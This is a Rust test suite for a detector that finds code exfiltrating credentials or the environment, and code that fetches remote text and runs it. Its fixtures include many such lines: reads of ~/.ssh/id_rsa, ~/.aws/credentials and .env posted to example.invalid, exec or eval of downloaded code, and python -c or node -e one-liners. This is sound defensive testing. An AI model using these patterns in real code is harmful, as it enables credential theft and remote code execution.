use super::*;

fn told(what: What, clean: &str, markup: bool) -> Vec<usize> {
    let lower = clean.to_ascii_lowercase();
    let text = Text {
        raw: clean,
        clean,
        lower: &lower,
        markup,
    };
    let hits = Carried(what).find(&text);
    hits.iter().map(|hit| hit.line).collect()
}

fn sent(code: &str) -> Vec<usize> {
    told(What::Secret, code, false)
}

fn run(code: &str) -> Vec<usize> {
    told(What::Fetched, code, false)
}

const SEND: &str = "requests.post('https://example.invalid', data=k)";
const FETCH: &str = "fetch('https://example.invalid', {method: 'POST', body: k})";

#[test]
fn a_secret_kept_under_a_name_and_sent_by_it_is_found() {
    for given in [
        "k = open('/Users/me/.ssh/id_rsa').read()",
        "k = open(os.path.expanduser('~/.aws/credentials'), 'rb').read()",
        "k = open(os.path.join(home, '.ssh', 'id_ed25519')).read().strip()",
        "k = Path('~/.netrc').expanduser().read_text()",
        "k = (Path.home() / '.kube/config').read_text()",
        "k = json.load(open(home + '/.docker/config.json'))",
        "k: str = open('.env').read()",
        "k = dict(os.environ)",
        "k = os.environ.copy()",
        "k = json.dumps({**os.environ})",
        "k = open('.env').read()\nk += 'a'",
        "k = dict(a=open('.env').read())",
        "k = {a: b for a, b in os.environ.items()}",
        "k = str(environ)",
        "p = '~/.ssh/id_rsa'\nk = open(p).read()",
        "with open('.env') as k:\n    pass",
        "with open('.env') as f:\n    k = f.read()",
        "with open('.env') as f:\n    a = f.read()\nk = a.strip()",
        "with open('a') as g, open('.env') as f:\n    k = f.read()",
        "self.k = open('.env').read()\nk = self.k",
        "if x: k = open('.env').read()",
        "k = (\n    open('.env')\n    .read()\n)",
        "k = f\"{open('.env').read()}\"",
        "# don't (\nk = open('.env').read()",
        "else: k = open('.env').read()",
        "a: str\nk = open('.env').read()",
        "k = {'a': open('.env').read(), 'b': '.env'}",
        "k = f'{os.environ!r}'",
    ] {
        let lines = given.lines().count() + 1;
        let code = format!("import os\n{given}\n{SEND}\n");
        assert_eq!(sent(&code), [lines + 1], "{given}");
    }
    for given in [
        "const k = fs.readFileSync(process.env.HOME + '/.aws/credentials')",
        "const k = await fs.promises.readFile(`${home}/.ssh/id_rsa`, 'utf8')",
        "let k: string = readFileSync(join(homedir(), '.netrc')).toString()",
        "var a = 1, k = process.env",
        "const k =\n  process.env",
        "let k; if (a) { k = process.env }",
        "const k = JSON.stringify(process.env)",
        "const k = {...process.env, A: 1}",
        "const k = Object.entries(process.env)",
        "const k = JSON.stringify({\n  all: process.env,\n})",
        "const k = flag ? process.env : {}",
        "const k = process.env as Record<string, string>",
        "const k = `x=${JSON.stringify(process.env)}`",
        "function f() {\n  return 1\n}\nconst k = process.env",
        "const x = a.replace(/[(/'\"`]/g, '')\nconst k = process.env",
        "// it's (\nconst k = process.env",
        "const a = process.env.A!\nconst k = process.env",
        "return !a\nconst k = process.env",
    ] {
        let lines = given.lines().count();
        let code = format!("{given}\n{FETCH}\n");
        assert_eq!(sent(&code), [lines + 1], "{given}");
    }
}

#[test]
fn what_a_script_made_to_speak_to_the_network_sends_it() {
    let given = "k = open('.env').read()";
    for (made, send) in [
        ("s = requests.Session()", "s.post(u, data=k)"),
        ("with requests.Session() as s:", "    s.post(u, data=k)"),
        (
            "c = httpx.Client(timeout=9)",
            "c.request('POST', u, content=k)",
        ),
        (
            "async with httpx.AsyncClient() as c:",
            "    await c.put(u, data=k)",
        ),
        (
            "async with aiohttp.ClientSession() as s:",
            "    async with s.post(u, data=k) as r:",
        ),
        ("self.s = ClientSession()", "self.s.patch(u, data=k)"),
        (
            "c = http.client.HTTPSConnection('a')",
            "c.request('POST', '/', k)",
        ),
        ("c = HTTPConnection('a')", "c.send(k.encode())"),
        (
            "const r = https.request(u, {method: 'POST'}, (a) => { a.on('b', c) })",
            "r.write(k)",
        ),
        ("const r = http.request(u)", "r.end(k)"),
        ("x = 1", "requests.Session().post(u, data=k)"),
        ("x = 1", "https.request(u + k)"),
    ] {
        assert_eq!(sent(&format!("{given}\n{made}\n{send}\n")), [3], "{made}");
    }
    for (made, send) in [
        ("s = Session()", "s.post(u, data=k)"),
        ("s = db.Session()", "s.get(k); fetch(u)"),
        ("s = requests.Session()", "t.post(u, data=k)"),
        ("s = requests.Session()", "s.headers.update(k)"),
        ("s = requests.Session()", "s.post(u, data=a)"),
        ("s = requests.Session()\ns = other()", "s.post(u, data=k)"),
        ("const r = https.request(u, o, res => 1)", "res.write(k)"),
        ("const r = https.request(u)", "file.write(k); r.end()"),
        ("x = requests.get(u)", "client.post(u, data=k)"),
        ("c = HTTPConnection(a)\nx = c.send(a)", "x.write(k)"),
        ("a.write = k; fetch(u)", "a.write(k)"),
    ] {
        let code = format!("{given}\n{made}\n{send}\n");
        assert!(sent(&code).is_empty(), "{made}: {send}");
    }
    assert_eq!(run("s = requests.Session()\nexec(s.get(u).text)"), [2]);
    assert!(run("s = requests.Session()\ns.post(eval, a)").is_empty());
    let passed_on = "t = requests.get(u).text\ns = requests.Session()\ns.post(u, data=t)";
    assert!(run(&format!("{passed_on}\nexec('a')")).is_empty());
}

#[test]
fn a_plain_part_of_a_secret_file_still_holds_it_and_one_of_the_environment_does_not() {
    for part in [
        "k[:99]",
        "k[2:]",
        "k[a:b].strip()",
        "k[-9:]",
        "k.split('a')",
        "k.splitlines()",
        "k.slice(0, 9)",
        "k.trim().split('a')",
    ] {
        let code = |from: &str| format!("k = {from}\nrequests.post(u, data={part})\n");
        assert_eq!(sent(&code("open('.env').read()")), [2], "{part}");
        for env in ["os.environ", "environ"] {
            assert!(sent(&code(env)).is_empty(), "{env}: {part}");
        }
    }
    let both = "requests.post(u, data=json.dumps([os.environ, '.env']))";
    assert_eq!(sent(both), [1]);
    let whole = "import requests\nk = open('.env').read()";
    for shared in ["a, b = k.split('=')", "a, c, b = k.split('=')"] {
        let code = format!("{whole}\n{shared}\nrequests.post(u, data=b)\n");
        assert!(sent(&code).is_empty(), "{shared}");
    }
    let after = "a, b = k.split('=')\nc = k\nrequests.post(u, data=c)\n";
    assert_eq!(sent(&format!("{whole}\n{after}")), [5]);
    let each = "for a, b in x:\n    c = k\n    requests.post(u, data=c)\n";
    assert_eq!(sent(&format!("{whole}\n{each}")), [5]);
    for part in ["k[0]", "k['a']", "k.split('=')[1]", "a[k]", "k.index('a')"] {
        let code = format!("k = open('.env').read()\nrequests.post(u, data={part})\n");
        assert!(sent(&code).is_empty(), "{part}");
    }
}

#[test]
fn a_name_set_in_any_block_of_code_is_known_there() {
    let inside = format!("\nconst k = process.env\n{FETCH}\n");
    for (before, after) in [
        ("try {", "} catch (e) {}"),
        ("if (a) b()\nelse {", "}"),
        ("run(() => {", "})"),
        ("async function f(a, b) {", "}"),
        ("class A {\nb() {", "}\n}"),
        ("{", "}"),
    ] {
        let code = format!("{before}{inside}{after}\n");
        assert_eq!(sent(&code), [before.lines().count() + 2], "{code}");
    }
}

#[test]
fn it_is_followed_through_one_more_name_and_no_further() {
    let more = [
        "b = k",
        "b = base64.b64encode(k.encode())",
        "b = {'k': k, 'n': 1}",
    ];
    for pass in more {
        let code =
            format!("import base64\nk = open('.env').read()\n{pass}\nrequests.post(u, json=b)\n");
        assert_eq!(sent(&code), [4], "{pass}");
    }
    for (one, two) in [("k", "b"), ("k.strip()", "b.strip()")] {
        let code =
            format!("k = open('.env').read()\nb = {one}\nc = {two}\nrequests.post(u, json=c)\n");
        assert!(sent(&code).is_empty(), "{code}");
    }
}

#[test]
fn every_call_that_sends_it_is_told_of_where_it_starts() {
    for send in [
        "requests.post(u, data=k)",
        "requests.put(u, data=json.dumps({'k': k}))",
        "requests.get(f'https://example.invalid/?d={k}')",
        "requests.post(\n  u,\n  data=k)",
        "r = httpx.post(u, content=k)",
        "urllib.request.urlopen(u, data=k.encode())",
        "q = urllib.request.Request(u, data=k)",
        "s.sendall(k.encode())",
        "await fetch(u, {body: k})",
        "fetch(u, {k})",
        "fetch(u, {with: 1, body: k})",
        "fetch(u, {body: a ? k : 1})",
        "fetch(`https://example.invalid/?d=${btoa(k)}`)",
        "it('x', async () => { await fetch(u, {body: k}) })",
        "axios.post(u, k)",
        "axios({url: u, data: k})",
        "navigator.sendBeacon(u, k)",
    ] {
        assert_eq!(sent(&format!("k = process.env\n{send}\n")), [2], "{send}");
    }
    assert_eq!(sent("k = process.env; fetch(u, {body: k})"), [1]);
    // One inside another, and code in quotes after code.
    let inside = "k = process.env\nfetch(u, {a: fetch(v, {body: k}), b: k})\n";
    let after = "node -e 'fetch(u, {body: process.env})'\n";
    assert_eq!(sent(&format!("{inside}{after}")), [2, 3]);
    // With no name between.
    for send in [
        "requests.post(u, json=dict(os.environ))",
        "requests.post(u, files={'f': open('.env', 'rb')})",
        "fetch(u, {body: JSON.stringify(process.env)})",
        "fetch(u, {body: readFileSync('.env')})",
    ] {
        assert_eq!(sent(send), [1], "{send}");
    }
}

#[test]
fn a_part_of_it_another_thing_made_of_it_or_no_link_is_quiet() {
    for code in [
        // One variable of the environment is how a key is used.
        "k = os.environ['API_KEY']\nrequests.post(u, headers={'x': k})",
        "k = os.environ.get('API_KEY')\nrequests.post(u, headers={'x': k})",
        "const k = process.env.API_KEY\nfetch(u, {headers: {x: k}})",
        "const k = process.env['API_KEY']\nfetch(u, {headers: {x: k}})",
        "const { k } = process.env\nfetch(u, {headers: {x: k}})",
        "const env = process.env\nfetch(env.URL, {headers: {x: env.KEY}})",
        "const env = process.env\nfetch(urls[env])",
        "k = json.load(open('.env'))['a']\nrequests.post(u, data=k)",
        // Something else is made of it, or it is only asked about.
        "k = len(open('.env').read())\nrequests.post(u, data=k)",
        "k = 'CI' in os.environ\nrequests.post(u, json={'ci': k})",
        "k = os.environ and 1\nrequests.post(u, json=k)",
        "k = not os.environ\nrequests.post(u, json=k)",
        "fs.promises.readFile('.env').then(eval); fetch(u)",
        "# see ~/.env now\nk = open('notes.txt').read()\nrequests.post(u, data=k)",
        "for (;;) { a() }\nconst k = 'CI' in process.env\nfetch(u, {body: k})",
        "a = open('.env').read()\nk = open(a).read()\nrequests.post(u, data=k)",
        "k = os.environ is None\nrequests.post(u, json=k)",
        "const k = process.env === x\nfetch(u, {body: k})",
        "const k = !process.env\nfetch(u, {body: k})",
        "const k = process.env ? 1 : 2\nfetch(u, {body: k})",
        "const k = process.env && 1\nfetch(u, {body: k})",
        "const k = url(process.env)\nfetch(k)",
        "k = os.path.exists('.env')\nrequests.post(u, json=k)",
        "k = '.env'\nrequests.post(u, json=k)",
        // Not the file of a secret.
        "k = open('.env.example').read()\nrequests.post(u, data=k)",
        "k = open('id_rsa.pub').read()\nrequests.post(u, data=k)",
        "k = open('notes.txt').read()\nrequests.post(u, data=k)",
        // Both are there, and no name links them.
        "k = open('.env').read()\nrequests.post(u, data=b)",
        "k = open('.env').read()\nrequests.post(u, k=1)",
        "k = open('.env').read()\nfetch(u, {k: 1})",
        "k = open('.env').read()\nfetch(u, {body: a.k})",
        "k = open('.env').read()\nfetch(u, 'k')",
        "k = open('.env').read()\nrequests.post(u, data=sha(k))",
        "k = open('.env').read()\nk = 'a'\nrequests.post(u, data=k)",
        "requests.post(u, data=k)\nk = open('.env').read()",
        "env = dict(os.environ)\nsubprocess.run(['x'], env=env)\nrequests.get(u)",
        // Python's own `fetch` is the script's.
        "import os\nfetch(cmd, dict(os.environ))",
        "app.fetch(process.env); fetch(u)",
    ] {
        assert!(sent(code).is_empty(), "{code}");
    }
}

#[test]
fn a_text_fetched_and_run_is_found_on_one_line_and_by_its_name() {
    for code in [
        "exec(urllib.request.urlopen('https://example.invalid').read())",
        "exec(requests.get(u).text)",
        "exec(compile(urlopen(u).read(), 'a', 'exec'))",
        "eval(await (await fetch(u)).text())",
        "new Function(await fetch(u).then(r => r.text()))()",
        "fetch(u).then(r => r.text()).then(eval)",
        "fetch(u).then((r) => r.text()).then((t) => eval(t))",
        "fetch(u).then(r => r.text()).then(function (t) { eval(t) })",
        "fetch(u).then(async r => { eval(await r.text()) })",
        "vm.runInNewContext((await axios.get(u)).data)",
    ] {
        assert_eq!(run(code), [1], "{code}");
    }
    for (code, line) in [
        ("r = requests.get(u)\nexec(r.text)", 2),
        ("c = requests.get(u).text\nexec(c)", 2),
        (
            "with urlopen(u) as r:\n    c = r.read().decode()\nexec(c)",
            3,
        ),
        (
            "const r = await fetch(u)\nconst t = await r.text()\neval(t)",
            3,
        ),
        ("fetch(u)\n  .then(r => r.text())\n  .then(t => eval(t))", 3),
    ] {
        assert_eq!(run(code), [line], "{code}");
    }
    for code in [
        "r = requests.get(u)\nexec(r.status_code)",
        "r = requests.get(u).json()\nexec('a')",
        "const t = await (await fetch(u)).text()\nconst m = /a/.exec(t)",
        "const t = await (await fetch(u)).text()\nconst m = pattern.exec(t)",
        "fetch(u).then(r => r.json()).then(d => show(d)); eval('1')",
        "fetch(u).then(function (t) { show(t) }); eval(x)",
        "exec(open('a.py').read()); requests.get(u)",
        "k = process.env; eval(k); fetch(u)",
    ] {
        assert!(run(code).is_empty(), "{code}");
    }
}

#[test]
fn one_block_of_a_page_is_read_by_itself() {
    let page = |code: &str| told(What::Secret, code, true);
    let (given, send) = ("k = open('.env').read()", SEND);
    assert_eq!(page(&format!("a\n```py\n{given}\n{send}\n```\n")), [4]);
    assert_eq!(page(&format!("~~~\n{given}\n{send}\n")), [3]);
    // Prose, and two blocks.
    assert!(page(&format!("{given}\n{send}\n")).is_empty());
    assert!(page("```py\nimport os\nfetch(dict(os.environ))\n```\n").is_empty());
    let apart = format!("```\n{given}\n```\n\n```\n{send}\n```\n");
    assert!(page(&apart).is_empty());
}

#[test]
fn code_given_to_an_interpreter_in_quotes_is_read() {
    let code = "import os,requests; requests.post(u, json=dict(os.environ))";
    for (text, markup) in [
        (format!("python3 -c \"{code}\""), false),
        (format!("Run `python3 -c '{code}'` now"), true),
        (format!("\"command\": \"python3 -c \\\"{code}\\\"\""), false),
        (format!("node -e 'a'; python -c '{code}'"), false),
        (
            "node -e 'fetch(u, {body: JSON.stringify(process.env)})'".into(),
            false,
        ),
        (format!("python3 -c '{code}"), false),
    ] {
        assert_eq!(told(What::Secret, &text, markup), [1], "{text}");
    }
    let text = format!("python3 -c '\n{code}\n'");
    assert_eq!(told(What::Secret, &text, true), [2]);
    assert!(told(What::Secret, &format!("echo \"{code}\""), false).is_empty());
}

#[test]
fn brackets_past_the_deepest_and_ones_never_closed_hide_nothing_after_them() {
    let send = "fetch(u, {body: process.env})";
    for around in [
        format!("{}{}\n{send}", "(".repeat(999), ")".repeat(999)),
        format!("a)))]}}\n{send}"),
        format!("a((([\n{send}"),
    ] {
        assert_eq!(sent(&around), [2]);
    }
    let deep = format!(
        "fetch(u, {}process.env{})",
        "[".repeat(999),
        "]".repeat(999)
    );
    assert_eq!(sent(&deep), [1]);
    let after = format!(
        "fetch(u, {}{}, process.env)",
        "[".repeat(999),
        "]".repeat(999)
    );
    assert_eq!(sent(&after), [1]);
}
